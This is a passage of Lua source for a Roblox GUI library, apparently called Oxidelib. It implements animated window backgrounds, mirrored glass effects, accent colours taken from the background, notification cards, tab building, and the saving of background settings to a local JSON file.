		BG.clear(win)
		local layer = make("Frame", { Name = "OxidelibBackground", Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Visible = false, ZIndex = 0, Parent = win.Main })
		local labels = {}
		for i, id in ipairs(result.ids) do
			local img = make("ImageLabel", {
				Name = "Frame" .. i,
				Image = id,
				ScaleType = BG.SCALES[bg.scale] or Enum.ScaleType.Crop,
				BackgroundTransparency = 1,
				Size = UDim2.fromScale(1, 1),
				Visible = i == 1,
				ZIndex = 1,
				Parent = layer,
			})
			corner(img, 12)
			labels[i] = img
		end
		local tint = make("Frame", { Name = "Dim", Size = UDim2.fromScale(1, 1), BackgroundColor3 = C.WindowBg, BackgroundTransparency = 1 - bg.dim, ZIndex = 2, Parent = layer })
		tint:SetAttribute("Theme_BackgroundColor3", "WindowBg")
		corner(tint, 12)
		bg.layer, bg.tint, bg.labels, bg.delays = layer, tint, labels, result.delays
		bg.ids, bg.shown, bg.accent = result.ids, result, BG.toColor(result.accent)
		bg.index, bg.clock, bg.ready = 1, 0, false
		if #labels > 1 then
			bg.animConn = RunService.RenderStepped:Connect(function(dt)
				BG.step(win, dt)
			end)
			trackConn(win, bg.animConn)
		end
		local function current()
			return bg.labels == labels
		end
		task.spawn(function()
			BG.preload({ labels[1] }, 3, current)
			if not current() then
				return
			end
			layer.Visible = true
			BG.setGlass(win, true)
			BG.mirrorsOn(win)
			if #labels > 1 then
				BG.preload(labels, 20, current)
			end
			if current() then
				bg.ready = true
			end
		end)
	end

	function BG.toColor(t)
		if type(t) ~= "table" or type(t[1]) ~= "number" then
			return nil
		end
		return Color3.fromRGB(t[1], t[2] or 0, t[3] or 0)
	end

	function BG.textureSize(info)
		local w, h = info and tonumber(info.width), info and tonumber(info.height)
		if not (w and h) or w < 1 or h < 1 or w > 1024 or h > 1024 then
			return nil
		end
		return w, h
	end

	function BG.outsideMirrorShown(bg)
		for _, entry in ipairs(bg.hosts) do
			if not (entry.group and entry ~= bg.hotbarEntry and entry.host.Visible) then
				continue
			end
			local gui = entry.host:FindFirstAncestorWhichIsA("LayerCollector")
			if not gui or gui.Enabled then
				return true
			end
		end
		return false
	end

	function BG.mirrorDim(win, entry)
		local bg = win._bg
		if not (bg and entry.fade) then
			return
		end
		local top = 1 - math.max(bg.dim, tonumber(entry.opts.MinDim) or 0.45)
		entry.fade.Transparency = NumberSequence.new(top, top * (1 - math.clamp(tonumber(entry.opts.Fade) or 0.5, 0, 1)))
	end

	function BG.mirrorLayout(win, entry)
		local group, host = entry.group, entry.host
		if entry.kind ~= "reflect" or not (group and host and host.Parent) then
			return
		end
		local abs, unit = host.AbsoluteSize, host.Size.Y.Offset
		local w = (abs.Y > 0 and unit > 0) and abs.X * unit / abs.Y or abs.X
		group.AnchorPoint = host.AnchorPoint
		group.Position = host.Position
		group.Size = UDim2.fromOffset(math.floor(w + 0.5), unit)
		group.Visible = host.Visible
		local img, size = entry.img, win.Main.Size
		if img and size.X.Offset > 0 then
			local grow = math.max(1, w / size.X.Offset)
			img.Size = UDim2.fromOffset(math.ceil(size.X.Offset * grow), math.ceil(size.Y.Offset * grow))
			img.Position = UDim2.new(0.5, 0, 0, size.Y.Offset - host.Position.Y.Offset)
		end
	end

	function BG.makeMirror(win, entry)
		local bg = win._bg
		local host, opts = entry.host, entry.opts
		if not (bg and bg.ids and host and host.Parent) then
			return
		end
		local reflect = entry.kind == "reflect"
		local dimKey = opts.DimKey or (reflect and "HotbarBg" or "CardBg")
		if not C[dimKey] then
			dimKey = "CardBg"
		end
		local group = make("CanvasGroup", {
			Name = "OxidelibReflection",
			BackgroundTransparency = 1,
			Size = UDim2.fromScale(1, 1),
			ZIndex = tonumber(opts.ZIndex) or 1,
			Parent = reflect and host.Parent or host,
		})
		if (tonumber(opts.Corner) or 0) > 0 then
			corner(group, tonumber(opts.Corner))
		end
		if reflect then
			make("Frame", { Name = "Base", BackgroundColor3 = C[dimKey], Size = UDim2.fromScale(1, 1), ZIndex = 1, Parent = group }):SetAttribute("Theme_BackgroundColor3", dimKey)
		end
		local img = make("ImageLabel", {
			Name = "Picture",
			Image = bg.ids[bg.index or 1] or bg.ids[1],
			BackgroundTransparency = 1,
			ScaleType = Enum.ScaleType.Crop,
			Size = UDim2.fromScale(1, 1),
			ZIndex = 2,
			Parent = group,
		})
		local imgs = { img }
		if reflect then
			img.AnchorPoint = Vector2.new(0.5, 0)
			img.ScaleType = BG.SCALES[bg.scale] or Enum.ScaleType.Crop
		end
		if reflect or opts.Flip then
			local tw, th = BG.textureSize(bg.shown)
			if tw then
				img.ImageRectOffset = Vector2.new(0, th)
				img.ImageRectSize = Vector2.new(tw, -th)
			else
				img.Rotation = 180
			end
		end
		local dim = make("Frame", { Name = "Dim", BackgroundColor3 = C[dimKey], Size = UDim2.fromScale(1, 1), ZIndex = 3, Parent = group })
		dim:SetAttribute("Theme_BackgroundColor3", dimKey)
		entry.fade = make("UIGradient", { Rotation = 90, Parent = dim })
		entry.group, entry.img, entry.imgs, entry.conns = group, img, imgs, {}
		if reflect then
			for _, prop in ipairs({ "AbsoluteSize", "Position", "Visible" }) do
				table.insert(
					entry.conns,
					host:GetPropertyChangedSignal(prop):Connect(function()
						BG.mirrorLayout(win, entry)
					end)
				)
			end
			BG.mirrorLayout(win, entry)
		end
		BG.mirrorDim(win, entry)
	end

	function BG.mirrorsOff(win)
		local bg = win._bg
		if not bg then
			return
		end
		for _, entry in ipairs(bg.hosts or {}) do
			for _, c in ipairs(entry.conns or {}) do
				c:Disconnect()
			end
			if entry.group then
				entry.group:Destroy()
			end
			entry.group, entry.img, entry.imgs, entry.fade, entry.conns = nil, nil, nil, nil, nil
		end
		bg.mirrored = false
	end

	function BG.mirrorsOn(win)
		local bg = BG.state(win)
		BG.mirrorsOff(win)
		if not bg.ids then
			return
		end
		if not bg.hotbarEntry and win._hotbar then
			bg.hotbarEntry = { host = win._hotbar, kind = "reflect", opts = { Corner = 11, ZIndex = 2 } }
			table.insert(bg.hosts, 1, bg.hotbarEntry)
		end
		for i = #bg.hosts, 1, -1 do
			local entry = bg.hosts[i]
			if entry.host and entry.host.Parent then
				BG.makeMirror(win, entry)
			elseif entry ~= bg.hotbarEntry then
				table.remove(bg.hosts, i)
			end
		end
		bg.mirrored = true
		BG.paintHotbar(win)
		BG.syncAccent()
	end

	function BG.hotbarGlass(win)
		local bg = win._bg
		return bg ~= nil and bg.mirrored == true and bg.hotbarEntry ~= nil and bg.hotbarEntry.group ~= nil
	end

	function BG.tabLook(win, tab, state, instant)
		local glass = BG.hotbarGlass(win)
		local accent = glass and win._bg.accent or nil
		local goal
		if glass then
			goal = {
				BackgroundColor3 = accent or C.HotbarActive,
				BackgroundTransparency = (state == "active" and 0.55) or (state == "hover" and 0.8) or 1,
			}
		else
			goal = {
				BackgroundColor3 = (state == "active" and C.HotbarActive) or (state == "hover" and C.HotbarHover) or C.HotbarBg,
				BackgroundTransparency = 0,
			}
		end
		local dotColor = accent or C.Accent
		if instant then
			for k, v in pairs(goal) do
				tab._hBtn[k] = v
			end
			if tab._hDot then
				tab._hDot.BackgroundColor3 = dotColor
			end
		else
			tween(tab._hBtn, goal)
			if tab._hDot then
				tween(tab._hDot, { BackgroundColor3 = dotColor })
			end
		end
	end

	function BG.paintHotbar(win)
		local hb = win._hotbar
		if not hb then
			return
		end
		local glass = BG.hotbarGlass(win)
		hb.BackgroundTransparency = glass and 1 or 0
		for _, tab in ipairs(win._tabs or {}) do
			BG.tabLook(win, tab, win._activeTab == tab and "active" or "idle")
		end
		local line = hb:FindFirstChildOfClass("UIStroke")
		local grad = line and line:FindFirstChildOfClass("UIGradient")
		if not grad then
			return
		end
		local accent = glass and win._bg.accent
		if accent then
			local mid = accent:Lerp(C.HotbarBorder, 0.55)
			grad.Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0, accent),
				ColorSequenceKeypoint.new(0.15, mid),
				ColorSequenceKeypoint.new(0.85, mid),
				ColorSequenceKeypoint.new(1, accent),
			})
		else
			refreshEdgeGradient(grad)
		end
	end

	BG.ACCENT_TWEEN = TweenInfo.new(0.45, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)

	function BG.freeColor(color, key)
		local r, g, b = math.floor(color.R * 255 + 0.5), math.floor(color.G * 255 + 0.5), math.floor(color.B * 255 + 0.5)
		local step = b < 128 and 1 or -1
		for _ = 1, 16 do
			local c = Color3.fromRGB(r, g, b)
			local hex, taken = c:ToHex(), false
			for other, value in pairs(C) do
				if other ~= key and value:ToHex() == hex then
					taken = true
					break
				end
			end
			if not taken then
				return c
			end
			b += step
		end
		return Color3.fromRGB(r, g, b)
	end

	function BG.useAccent(color)
		local base = BG.themeAccent
		for key, value in pairs(base) do
			C[key] = value
		end
		if not color then
			return
		end
		local hue, sat = color:ToHSV()
		local _, baseSat = base.Accent:ToHSV()
		local keep = baseSat > 0.05 and math.min(1, sat / baseSat) or 1
		C.Accent = BG.freeColor(color, "Accent")
		for _, key in ipairs(BG.ACCENT_KEYS) do
			if key ~= "Accent" then
				local _, s, v = base[key]:ToHSV()
				C[key] = BG.freeColor(Color3.fromHSV(hue, s * keep, v), key)
			end
		end
	end

	function BG.syncAccent()
		local color, shown = nil, false
		for _, win in ipairs(Library._windowObjects) do
			local bg = win._bg
			if bg and bg.mirrored and win.ScreenGui and win.ScreenGui.Parent then
				shown, color = true, bg.accent
			end
		end
		if shown then
			BG.previewAccent = nil
		else
			color = BG.previewAccent
		end
		if Library.AccentFromBackground == false then
			color = nil
		end
		if color == BG.accentColor then
			return
		end
		BG.accentColor = color
		BG.useAccent(color)
		BG.repaint(BG.ACCENT_TWEEN)
	end

	function BG.notePath()
		return string.gsub(tostring(Library.BackgroundFolder or "Oxidelib/backgrounds"), "/+$", "") .. "/last.json"
	end
	function BG.readNote()
		local path = BG.notePath()
		if not BG.fileExists(path) then
			return {}
		end
		local ok, note = pcall(function()
			return HttpService:JSONDecode(readfile(path))
		end)
		return (ok and type(note) == "table") and note or {}
	end
	function BG.note(fields)
		if not hasFileApi() then
			return
		end
		local note = BG.readNote()
		local changed = false
		for k, v in pairs(fields) do
			if note[k] ~= v then
				note[k], changed = v, true
			end
		end
		if not changed then
			return
		end
		pcall(function()
			BG.makeFolders((string.match(BG.notePath(), "^(.*)/[^/]*$")) or "")
			writeLarge(BG.notePath(), HttpService:JSONEncode(note))
		end)
	end

	function BG.lastWindow()
		for index = #Library._windowObjects, 1, -1 do
			local window = Library._windowObjects[index]
			if window and window.ScreenGui and window.ScreenGui.Parent then
				return window
			end
		end
		return nil
	end

	function Window:SetBackground(source, settings)
		local bg = BG.state(self)
		settings = settings or {}
		if settings.Dim ~= nil then
			bg.dim = math.clamp(tonumber(settings.Dim) or bg.dim, 0, 1)
		end
		if settings.CardTransparency ~= nil then
			bg.cards = math.clamp(tonumber(settings.CardTransparency) or bg.cards, 0, 1)
		end
		if settings.Speed ~= nil then
			bg.speed = math.clamp(tonumber(settings.Speed) or bg.speed, 0, 10)
		end
		if settings.Scale ~= nil then
			bg.scale = BG.scaleMode(settings.Scale) or bg.scale
		end
		bg.token += 1
		local token = bg.token
		local function status(text)
			bg.status = text
			if typeof(settings.OnStatus) == "function" then
				task.spawn(settings.OnStatus, text)
			end
		end
		if source == nil or source == false or source == "" then
			BG.clear(self)
			BG.setGlass(self, false)
			bg.source, bg.info = nil, nil
			status("off")
			BG.previewAccent = nil
			BG.syncAccent()
			BG.note({ source = "" })
			return true
		end
		BG.clear(self)
		BG.setGlass(self, false)
		bg.source, bg.info = nil, nil
		status("loading")
		local mainSize = self.Main.Size
		local tw, th = mainSize.X.Offset, mainSize.Y.Offset
		if tw < 2 or th < 2 then
			tw, th = self.Main.AbsoluteSize.X, self.Main.AbsoluteSize.Y
		end
		local target = Vector2.new(math.max(1, math.floor(tw)), math.max(1, math.floor(th)))
		local function alive()
			return token == bg.token and not self._destroyed
		end
		local ok, result, err = pcall(BG.resolve, source, settings, target, status, alive)
		if not ok then
			result, err = nil, tostring(result)
		end
		if token ~= bg.token or self._destroyed then
			return false, "a newer background replaced this one"
		end
		if not result then
			status("failed")
			BG.previewAccent = nil
			BG.syncAccent()
			return false, err
		end
		BG.show(self, result)
		bg.source, bg.info = source, result
		status("ready")
		local kind = type(source)
		BG.note({ source = (kind == "string" or kind == "number") and tostring(source) or "", scale = bg.scale, speed = bg.speed })
		return true, result
	end

	function Window:ClearBackground()
		return self:SetBackground(nil)
	end

	function Window:SetBackgroundDim(v)
		local bg = BG.state(self)
		bg.dim = math.clamp(tonumber(v) or bg.dim, 0, 1)
		if bg.tint then
			bg.tint.BackgroundTransparency = 1 - bg.dim
		end
		for _, entry in ipairs(bg.hosts) do
			BG.mirrorDim(self, entry)
		end
		BG.glassMask(self)
		return bg.dim
	end

	function Window:SetBackgroundCardTransparency(v)
		local bg = BG.state(self)
		bg.cards = math.clamp(tonumber(v) or bg.cards, 0, 1)
		if bg.glass then
			for inst in pairs(bg.orig) do
				BG.glassOne(self, inst)
			end
		end
		return bg.cards
	end

	function Window:SetBackgroundSpeed(v)
		local bg = BG.state(self)
		bg.speed = math.clamp(tonumber(v) or bg.speed, 0, 10)
		return bg.speed
	end

	function Window:SetBackgroundScale(v)
		local bg = BG.state(self)
		bg.scale = BG.scaleMode(v) or bg.scale
		for _, img in ipairs(bg.labels or {}) do
			img.ScaleType = BG.SCALES[bg.scale]
		end
		for _, img in ipairs(bg.hotbarEntry and bg.hotbarEntry.imgs or {}) do
			img.ScaleType = BG.SCALES[bg.scale]
		end
		if bg.source then
			BG.note({ scale = bg.scale })
		end
		return bg.scale
	end

	function Window:GetBackgroundStatus()
		local bg = BG.state(self)
		return bg.status, bg.info
				and {
					kind = bg.info.kind,
					frames = #bg.info.ids,
					width = bg.info.width,
					height = bg.info.height,
					sourceWidth = bg.info.sourceWidth,
					sourceHeight = bg.info.sourceHeight,
				}
			or nil
	end

	function Window:GetBackgroundAccent()
		local bg = self._bg
		return bg and bg.mirrored and bg.accent or nil
	end

	function Window:AddBackgroundMirror(host, opts)
		if typeof(host) ~= "Instance" or not host:IsA("GuiObject") then
			return nil
		end
		local bg = BG.state(self)
		for i = #bg.hosts, 1, -1 do
			local entry = bg.hosts[i]
			if not (entry ~= bg.hotbarEntry and (entry.host == host or not (entry.host and entry.host.Parent))) then
				continue
			end
			for _, c in ipairs(entry.conns or {}) do
				c:Disconnect()
			end
			if entry.group then
				entry.group:Destroy()
			end
			table.remove(bg.hosts, i)
		end
		local entry = { host = host, kind = "fill", opts = type(opts) == "table" and opts or {} }
		table.insert(bg.hosts, entry)
		if bg.mirrored then
			BG.makeMirror(self, entry)
		end
		return function()
			local i = table.find(bg.hosts, entry)
			if i then
				table.remove(bg.hosts, i)
			end
			if entry.group then
				entry.group:Destroy()
			end
			entry.group, entry.img, entry.imgs, entry.fade = nil, nil, nil, nil
		end
	end

	function Library:SetBackground(source, settings)
		for index = #Library._windowObjects, 1, -1 do
			local window = Library._windowObjects[index]
			if window and window.ScreenGui and window.ScreenGui.Parent then
				return window:SetBackground(source, settings)
			end
		end
		return false, "create a window before calling Library:SetBackground"
	end

	function Window:HasBackground()
		local bg = self._bg
		return bg ~= nil and bg.mirrored == true
	end

	function Library:HasBackground()
		local window = BG.lastWindow()
		return window ~= nil and window:HasBackground()
	end

	function Library:GetBackgroundAccent()
		local window = BG.lastWindow()
		return window and window:GetBackgroundAccent() or nil
	end

	function Library:AddBackgroundMirror(host, opts)
		local window = BG.lastWindow()
		return window and window:AddBackgroundMirror(host, opts) or nil
	end

	function Window:SetVisible(v)
		self.ScreenGui.Enabled = v == true
	end
	function Window:Toggle()
		self.ScreenGui.Enabled = not self.ScreenGui.Enabled
		return self.ScreenGui.Enabled
	end
	function Window:SetUIVisible(v)
		if self._setUIVisible then
			return self._setUIVisible(v == true)
		end
		self.ScreenGui.Enabled = v == true
		return v == true
	end
	function Window:ToggleUI()
		return self:SetUIVisible(not self._uiVisible)
	end
	function Window:SetFocusGlow(v)
		self._focusGlowOn = v ~= false
		return self._focusGlowOn
	end
	function Library:SetFocusGlow(v)
		for _, window in ipairs(Library._windowObjects) do
			window:SetFocusGlow(v)
		end
		return v ~= false
	end
	function Window:SetProfileVisible(v)
		if not self._setProfileVisible then
			return false
		end
		self._profileOpen = self._setProfileVisible(v == true)
		return self._profileOpen
	end
	function Window:ToggleProfile()
		return self:SetProfileVisible(not self._profileOpen)
	end
	function Window:SetLogo(id)
		self._logoAsset = normalizeAssetId(id)
		if self.Logo then
			self.Logo.Image = self._logoAsset
		end
		if self.Watermark then
			self.Watermark.Image = self._logoAsset
		end
		return self._logoAsset
	end

	function Window:Notify(opts)
		if type(opts) == "string" then
			opts = { Content = opts }
		end
		opts = opts or {}
		local holder = self._notificationHolder
		if not holder or not holder.Parent then
			return nil
		end
		local style = getNotificationStyle(opts.Type)
		local tone = (style == NOTIFICATION_STYLES.info and BG.accentColor) and C.Accent or style.Color
		local dur = tonumber(opts.Duration)
		if dur == nil then
			dur = 4
		end
		dur = math.max(dur, 0)
		self._notificationOrder = self._notificationOrder + 1
		local title = tostring(opts.Title or style.Name)
		local body = tostring(opts.Content or opts.Description or opts.Message or "Notification")
		local slot = make(
			"Frame",
			{ Name = "NotificationSlot", Size = UDim2.new(1, 0, 0, 62), BackgroundTransparency = 1, LayoutOrder = self._notificationOrder, ZIndex = 200, Parent = holder }
		)
		local card = make("CanvasGroup", {
			Name = style.Name .. "Notification",
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, 12, 0, 0),
			Size = UDim2.fromScale(1, 1),
			BackgroundColor3 = C.White,
			GroupTransparency = 1,
			ClipsDescendants = true,
			ZIndex = 201,
			Parent = slot,
		})
		corner(card, 6)
		stroke(card, C.Border)
		card:SetAttribute("Theme_BackgroundColor3", nil)
		local cardGrad = make("UIGradient", { Rotation = 90, Parent = card })
		cardGrad:SetAttribute("ThemeGradient_Top", "CardBg")
		cardGrad:SetAttribute("ThemeGradient_Bottom", "Accent")
		cardGrad:SetAttribute("ThemeGradient_Strength", 0.5)
		refreshVerticalFade(cardGrad)
		local shimmer = make("Frame", { Name = "Shimmer", Size = UDim2.fromScale(1, 1), ZIndex = 1, BackgroundColor3 = Color3.fromRGB(255, 255, 255), Parent = card })
		shimmer:SetAttribute("Theme_BackgroundColor3", nil)
		corner(shimmer, 6)
		local unmirror = self:AddBackgroundMirror(card, { Corner = 6, ZIndex = 0, DimKey = "CardBg", MinDim = 0.5, Fade = 0.35 })
		local shimmerGrad = make("UIGradient", {
			Rotation = 45,
			Color = ColorSequence.new({
				ColorSequenceKeypoint.new(0.00, C.Accent),
				ColorSequenceKeypoint.new(0.42, C.Accent),
				ColorSequenceKeypoint.new(0.50, Color3.fromRGB(255, 255, 255)),
				ColorSequenceKeypoint.new(0.58, C.Accent),
				ColorSequenceKeypoint.new(1.00, C.Accent),
			}),
			Transparency = NumberSequence.new({
				NumberSequenceKeypoint.new(0.00, 1.0),
				NumberSequenceKeypoint.new(0.38, 1.0),
				NumberSequenceKeypoint.new(0.50, 0.55),
				NumberSequenceKeypoint.new(0.62, 1.0),
				NumberSequenceKeypoint.new(1.00, 1.0),
			}),
			Parent = shimmer,
		})
		shimmerGrad:SetAttribute("ThemeGradient_Edge", "Accent")
		local nGlowT = 0
		local shimmerConn = RunService.RenderStepped:Connect(function(dt)
			if not card or not card.Parent then
				if shimmerConn then
					shimmerConn:Disconnect()
				end
				return
			end
			nGlowT = (nGlowT + dt * 0.35) % 1
			shimmerGrad.Offset = Vector2.new(nGlowT * 2 - 1, 0)
		end)
		corner(make("Frame", { Position = UDim2.fromOffset(0, 10), Size = UDim2.fromOffset(3, 42), BackgroundColor3 = tone, ZIndex = 202, Parent = card }), 2)
		local iconHolder = make(
			"Frame",
			{ Position = UDim2.fromOffset(14, 17), Size = UDim2.fromOffset(28, 28), BackgroundColor3 = tone, BackgroundTransparency = 0.88, ZIndex = 202, Parent = card }
		)
		corner(iconHolder, 8)
		make("ImageLabel", {
			Image = style.Icon or ICONS.alert,
			ImageColor3 = tone,
			BackgroundTransparency = 1,
			AnchorPoint = Vector2.new(0.5, 0.5),
			Position = UDim2.fromScale(0.5, 0.5),
			Size = UDim2.fromOffset(15, 15),
			ScaleType = Enum.ScaleType.Fit,
			ZIndex = 203,
			Parent = iconHolder,
		})
		make("TextLabel", {
			Text = title,
			Font = Enum.Font.GothamBold,
			TextSize = 12,
			TextColor3 = tone,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextTruncate = Enum.TextTruncate.AtEnd,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(52, 8),
			Size = UDim2.new(1, -84, 0, 16),
			ZIndex = 202,
			Parent = card,
		})
		make("TextLabel", {
			Text = body,
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.TextGray,
			TextXAlignment = Enum.TextXAlignment.Left,
			TextYAlignment = Enum.TextYAlignment.Top,
			TextWrapped = true,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(52, 27),
			Size = UDim2.new(1, -64, 0, 26),
			ZIndex = 202,
			Parent = card,
		})
		local xb = make("TextButton", {
			Text = "×",
			Font = Enum.Font.Gotham,
			TextSize = 14,
			TextColor3 = C.TextDim,
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, -7, 0, 5),
			Size = UDim2.fromOffset(20, 20),
			BackgroundTransparency = 1,
			ZIndex = 204,
			Parent = card,
		})
		local closed = false
		local handle = {}
		local function close(reason)
			if closed then
				return
			end
			closed = true
			TweenService:Create(card, NOTIFICATION_TWEEN, { Position = UDim2.new(1, 12, 0, 0), GroupTransparency = 1 }):Play()
			task.delay(0.2, function()
				if slot and slot.Parent then
					slot:Destroy()
				end
				if unmirror then
					unmirror()
				end
			end)
			fire(opts.Callback or opts.OnClose, reason or "closed")
		end
		function handle:Close()
			close("manual")
		end
		function handle:IsOpen()
			return not closed
		end
		xb.MouseEnter:Connect(function()
			tween(xb, { TextColor3 = C.White })
		end)
		xb.MouseLeave:Connect(function()
			tween(xb, { TextColor3 = C.TextDim })
		end)
		xb.MouseButton1Click:Connect(function()
			close("manual")
		end)
		TweenService:Create(card, NOTIFICATION_TWEEN, { Position = UDim2.new(1, 0, 0, 0), GroupTransparency = 0 }):Play()
		if dur > 0 then
			task.delay(dur, function()
				close("timeout")
			end)
		end
		return handle
	end

	function Window:Destroy()
		self._destroyed = true
		for _, c in ipairs(self._connections or {}) do
			c:Disconnect()
		end
		table.clear(self._connections or {})
		if self._fpsEditableImage then
			pcall(function()
				self._fpsEditableImage:Destroy()
			end)
			self._fpsEditableImage = nil
		end
		local i = table.find(Library._windows, self.ScreenGui)
		if i then
			table.remove(Library._windows, i)
		end
		local j = table.find(Library._windowObjects, self)
		if j then
			table.remove(Library._windowObjects, j)
		end
		if self.ScreenGui then
			self.ScreenGui:Destroy()
		end
		BG.syncAccent()
	end

	function Window:_selectTab(tab)
		if self._activeTab == tab then
			return
		end
		local prev = self._activeTab
		self._activeTab = tab
		if prev then
			prev._page.Visible = false
			BG.tabLook(self, prev, "idle")
			tween(prev._hLabel, { TextColor3 = C.TextGray })
			if prev._hDot then
				tween(prev._hDot, { BackgroundTransparency = 1 })
			end
			if prev._hIconElement then
				if prev._hIconElement:IsA("ImageLabel") then
					tween(prev._hIconElement, { ImageColor3 = C.TextGray })
				elseif prev._hIconElement:IsA("TextLabel") then
					tween(prev._hIconElement, { TextColor3 = C.TextGray })
				end
			end
		end
		tab._page.Visible = true
		BG.tabLook(self, tab, "active")
		tween(tab._hLabel, { TextColor3 = C.White })
		if tab._hDot then
			tween(tab._hDot, { BackgroundTransparency = 0 })
		end
		if not tab._hIconElement then
			return
		end
		if tab._hIconElement:IsA("ImageLabel") then
			tween(tab._hIconElement, { ImageColor3 = C.White })
		elseif tab._hIconElement:IsA("TextLabel") then
			tween(tab._hIconElement, { TextColor3 = C.White })
		end
	end

	function Window:AddTab(opts)
		if type(opts) == "string" then
			opts = { Name = opts }
		end
		opts = opts or {}
		local name = opts.Name or "Tab"
		local win = self

		local iconType, iconValue = resolveIcon(opts.Icon)
		if not iconType then
			local autoKey = string.lower(name)
			if ICONS[autoKey] then
				iconType = "image"
				iconValue = ICONS[autoKey]
			else
				iconType = "text"
				iconValue = string.upper(string.sub(name, 1, 1))
			end
		end

		local hBtn = make("TextButton", {
			Text = "",
			AutomaticSize = Enum.AutomaticSize.X,
			Size = UDim2.new(0, 0, 1, 0),
			BackgroundColor3 = C.HotbarBg,
			ZIndex = 5,
			Parent = self._hotbarInner,
		})
		hBtn.LayoutOrder = #self._hotbarInner:GetChildren()
		corner(hBtn, 7)
		pad(hBtn, 0, 0, 12, 12)
		table.insert(win._noDrag, hBtn)

		local hRow = make("Frame", { BackgroundTransparency = 1, AutomaticSize = Enum.AutomaticSize.X, Size = UDim2.new(0, 0, 1, 0), ZIndex = 5, Parent = hBtn })
		make(
			"UIListLayout",
			{
				FillDirection = Enum.FillDirection.Horizontal,
				VerticalAlignment = Enum.VerticalAlignment.Center,
				SortOrder = Enum.SortOrder.LayoutOrder,
				Padding = UDim.new(0, 6),
				Parent = hRow,
			}
		)

		local hIconElement = createIconElement(
			make("Frame", { Size = UDim2.fromOffset(20, 20), BackgroundTransparency = 1, LayoutOrder = 1, ZIndex = 6, Parent = hRow }),
			iconType,
			iconValue,
			18,
			7
		)

		local hLabel = make("TextLabel", {
			Text = name,
			Font = Enum.Font.GothamMedium,
			TextSize = 12,
			TextColor3 = C.TextGray,
			BackgroundTransparency = 1,
			AutomaticSize = Enum.AutomaticSize.X,
			Size = UDim2.new(0, 0, 1, 0),
			LayoutOrder = 2,
			ZIndex = 6,
			Parent = hRow,
		})

		local hDot = make("Frame", {
			AnchorPoint = Vector2.new(0.5, 0),
			Position = UDim2.new(0.5, 0, 1, 4),
			Size = UDim2.fromOffset(4, 4),
			BackgroundColor3 = C.Accent,
			BackgroundTransparency = 1,
			ZIndex = 6,
			Parent = hBtn,
		})
		circle(hDot)

		local page = make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Visible = false, Parent = self._content })
		local header = make("Frame", { Size = UDim2.new(1, 0, 0, 88), BackgroundTransparency = 1, Parent = page })
		local headerPlate = make(
			"Frame",
			{ Name = "HeaderPlate", Position = UDim2.fromOffset(8, 8), Size = UDim2.new(1, -16, 1, -12), BackgroundColor3 = C.CardBg, Visible = false, ZIndex = 0, Parent = header }
		)
		corner(headerPlate, 10)
		stroke(headerPlate)
		headerPlate:SetAttribute("OxidelibPlate", true)

		local headerIconElement = createIconElement(
			make("Frame", { Size = UDim2.fromOffset(32, 32), Position = UDim2.fromOffset(14, 14), BackgroundTransparency = 1, Parent = header }),
			iconType,
			iconValue,
			26,
			3
		)
		if headerIconElement:IsA("ImageLabel") then
			headerIconElement.ImageColor3 = C.White
		elseif headerIconElement:IsA("TextLabel") then
			headerIconElement.TextColor3 = C.White
		end

		make("TextLabel", {
			Text = name,
			Font = Enum.Font.GothamBold,
			TextSize = 14,
			TextColor3 = C.White,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(54, 17),
			Size = UDim2.new(1, -70, 0, 14),
			Parent = header,
		})
		make("TextLabel", {
			Text = opts.Subtitle or "",
			Font = Enum.Font.Gotham,
			TextSize = 11,
			TextColor3 = C.TextDim,
			TextXAlignment = Enum.TextXAlignment.Left,
			BackgroundTransparency = 1,
			Position = UDim2.fromOffset(54, 33),
			Size = UDim2.new(1, -70, 0, 12),
			Parent = header,
		})
		local pillBar =
			make("Frame", { Position = UDim2.fromOffset(16, 54), Size = UDim2.new(1, -32, 0, 24), BackgroundTransparency = 1, ClipsDescendants = true, Parent = header })
		local pillScrollLeft = make(
			"TextButton",
			{
				Text = "‹",
				Font = Enum.Font.GothamBold,
				TextSize = 18,
				TextColor3 = C.TextGray,
				Size = UDim2.fromOffset(20, 24),
				BackgroundColor3 = C.WindowBg,
				Visible = false,
				Parent = pillBar,
			}
		)
		corner(pillScrollLeft, 6)
		table.insert(win._noDrag, pillScrollLeft)
		local pillScroll = make("ScrollingFrame", {
			Position = UDim2.fromOffset(24, 0),
			Size = UDim2.new(1, -48, 1, 0),
			BackgroundTransparency = 1,
			BorderSizePixel = 0,
			ScrollBarThickness = 0,
			ScrollingDirection = Enum.ScrollingDirection.X,
			AutomaticCanvasSize = Enum.AutomaticSize.X,
			CanvasSize = UDim2.new(),
			ClipsDescendants = true,
			Parent = pillBar,
		})
		table.insert(win._noDrag, pillScroll)
		local pillRow = make("Frame", { AutomaticSize = Enum.AutomaticSize.X, Size = UDim2.new(0, 0, 1, 0), BackgroundTransparency = 1, Parent = pillScroll })
		make("UIListLayout", { FillDirection = Enum.FillDirection.Horizontal, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = pillRow })
		local pillScrollRight = make("TextButton", {
			Text = "›",
			Font = Enum.Font.GothamBold,
			TextSize = 18,
			TextColor3 = C.TextGray,
			AnchorPoint = Vector2.new(1, 0),
			Position = UDim2.new(1, 0, 0, 0),
			Size = UDim2.fromOffset(20, 24),
			BackgroundColor3 = C.WindowBg,
			Visible = false,
			Parent = pillBar,
		})
		corner(pillScrollRight, 6)
		table.insert(win._noDrag, pillScrollRight)
		make("Frame", { Position = UDim2.new(0, 0, 1, -1), Size = UDim2.new(1, 0, 0, 1), BackgroundColor3 = C.Border, Parent = header })

		local tab = setmetatable({
			_window = win,
			_hBtn = hBtn,
			_hLabel = hLabel,
			_hDot = hDot,
			_hIconElement = hIconElement,
			_page = page,
			_pillBar = pillBar,
			_pillScroll = pillScroll,
			_pillRow = pillRow,
			_pillScrollLeft = pillScrollLeft,
